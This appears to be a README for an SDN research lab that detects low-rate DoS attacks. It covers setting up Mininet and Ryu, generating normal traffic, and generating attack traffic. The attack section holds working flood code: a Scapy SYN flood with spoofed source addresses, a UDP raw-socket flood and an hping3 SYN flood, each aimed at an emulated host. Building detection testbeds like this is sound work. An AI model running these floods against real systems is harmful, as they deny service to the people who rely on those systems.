
# Real-Time LDoS Detection and Traffic Simulation Environment

## 📦 Requirements Python Installation (3.8 or 3.10):

---Ubuntu 22.04+ or Debian-based OS


---Python Installation (3.8 or 3.10):

python3 –version 

sudo apt update
sudo apt install -y python3.8 python3.8-venv python3.8-dev

Make it the default (optional):

sudo update-alternatives --install /usr/bin/python3 python3 /usr/bin/python3.8 1

---Install Python 3.10+

Step 1: Add Deadsnakes PPA

sudo add-apt-repository ppa:deadsnakes/ppa
sudo apt update

Step 2: Install Python 3.10

sudo apt install -y python3.10 python3.10-venv python3.10-dev

Step 3: Set Python 3.10 as default (optional)

sudo update-alternatives --install /usr/bin/python3 python3 /usr/bin/python3.10 2

Install pip for the Installed Python

sudo apt install -y python3-pip

python3 --version
pip3 --version

---- Git install:

sudo apt install -y git

Verify Git Installation

git --version


---

##  Mininet Installation

```bash
sudo apt-get update
sudo apt-get install -y mininet
```

Or for full source installation:

```bash
git clone git://github.com/mininet/mininet
cd mininet
git tag  # list available versions
git checkout -b mininet-2.3.0 2.3.0  # or whatever version you wish to install
cd ..
sudo ./util/install.sh -a
```

---

## Ryu SDN Controller Installation

RYU SDN controller(v4.3.4): use virtual env for this;
Code:
1. Create a virtual environment: python3 -m venv my_ryu_env
2. Activate the virtual environment: source my_ryu_env/bin/activate
3. Install Ryu and eventlet: pip install ryu eventlet==0.30.2
4. Attempt to run ryu-manager –version: “‘bash
ryu-manager –version
5. Make simple switch 13 as a L4 switch.

----Install wireshark

sudo apt install -y wireshark

Allow Non-root Users to Capture Packets (Optional but Recommended)

sudo dpkg-reconfigure wireshark-common
sudo usermod -aG wireshark $USER

    

---Install Scapy


sudo apt install -y python3-pip
pip3 install scapy

 
python3 -m scapy

---Install tcpreplay

sudo apt install -y tcpreplay


tcpreplay --version


---

## Topology Creation

Create a file `custom_topology.py` with your desired topology:

```python
from mininet.topo import Topo

class CustomTopo(Topo):
    def build(self):
        h1 = self.addHost('h1')
        h2 = self.addHost('h2')
        h3 = self.addHost('h3')  # Could be attacker
        s1 = self.addSwitch('s1')

        self.addLink(h1, s1)
        self.addLink(h2, s1)
        self.addLink(h3, s1)

topos = {'customtopo': (lambda: CustomTopo())}
```

Run it:

```bash
sudo mn --custom custom_topology.py --topo customtopo --controller=remote --mac --link=tc
```

---

## Normal Traffic Generation

--- Using `iperf3`

Install:

```bash
sudo apt-get install -y iperf3
```

Start server on `h2`:

```bash
h2 iperf3 -s
```

Send traffic from `h1`:

```bash
h1 iperf3 -c 10.0.0.2 -t 60 -i 1
```

You can generate multiple concurrent flows using a script:

```bash
#!/bin/bash
SERVER_IP="10.0.0.2"
for i in {0..9}; do
  CPORT=$((5000 + i))
  h1 iperf3 -c $SERVER_IP -p 5201 --cport $CPORT -t 60 > /tmp/iperf_flow_$CPORT.log 2>&1 &
done
```

---

### Using D-ITG (Distributed Internet Traffic Generator)

Install:

```bash
sudo apt-get install -y build-essential libpcap-dev
wget http://traffic.comics.unina.it/software/ITG/codice/ITGManager.tar.gz
tar -xzf ITGManager.tar.gz
cd ITGManager
make
sudo make install
```

Generate traffic:

```bash
h2 ITGRecv &      # Start receiver
h1 ITGSend -a 10.0.0.2 -T UDP -C 1000 -c 512 -t 60000
```

---

## Attack Traffic Generation

### Using Scapy (SYN Flood Example)

Install:

```bash
pip3 install scapy
```

Create a script `syn_flood.py`:

```python
from scapy.all import *
import random

target_ip = "10.0.0.2"
target_port = 80

while True:
    ip = IP(src=RandIP(), dst=target_ip)
    tcp = TCP(sport=RandShort(), dport=target_port, flags="S")
    pkt = ip/tcp
    send(pkt, verbose=False)
```

Run from attacker host:

```bash
h3 python3 syn_flood.py
```

---

### Using Python Raw Sockets

```python
import socket

target_ip = "10.0.0.2"
target_port = 80
data = b"A" * 1024

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

while True:
    sock.sendto(data, (target_ip, target_port))
```

Run:

```bash
h3 python3 udp_flood.py
```

---

----using tcpdump to capture filtered packets:
sudo tcpdump -i eth0 -w captured packets.pcap host 10.0.0.2

---using hping3 
hping3 sudo hping3 -c 1000 -i u1 -S -p 80 10.0.0.2

## Sample Execution Steps

1. **Start Mininet Topology:**

   ```bash
   sudo mn --custom custom_topology.py --topo customtopo --controller=remote --mac --link=tc
   ```

2. **Start Ryu Controller:**

   ```bash
   ryu-manager path/to/your_ryu_controller.py
   ```

3. **Generate Normal Traffic:**

   ```bash
   h1 iperf3 -c 10.0.0.2 -t 60
   ```

4. **Generate Attack Traffic:**

   ```bash
   h3 python3 syn_flood.py
   ```

5. **Inspect with Wireshark or tshark:**

   ```bash
   sudo wireshark &
   ```


------Procedure:

After installing all the above software tools and their dependencies.
for mininet: create the custom topology in miniedit, check the start CLI
button in the miniedit GUI preferences, check the OpenFlow 1.3, also choose
the controller as remote.

-------- To run custom topology

1. In the created ’topo.py’ file add: topos=’mytopo’:(lambda:myNetwork())
at the end
2. sudo mn - -custom customTopo.py - -topo mytopo - -controller=remote,ip=127.0.0.1,
port=6633 - -switch ovsk,protocols=OpenFlow13 - -mac -i 10.0.0.0/8


-------- Run RYU controller

cmd: ryu-manager ryu.app.L4 switch

You will see packets being transmitted through the controller.

Set idle time to 10 seconds. when you set idle timout to 10secs the con-
trollers automatically deletes the installed flow entries after 10 secs including the default one.
For that, again install the default flow entries: ”sudo ovs-ofctl add-flow
{switch id} priority 0, actions=CONTROLLER:65535” for all the switches.

--- Transmit packets

• open xterm {host name} in mininet to send packets using either iperf
or tcpreplay.
• use host interface to send packets in the xterm terminal of hosts.

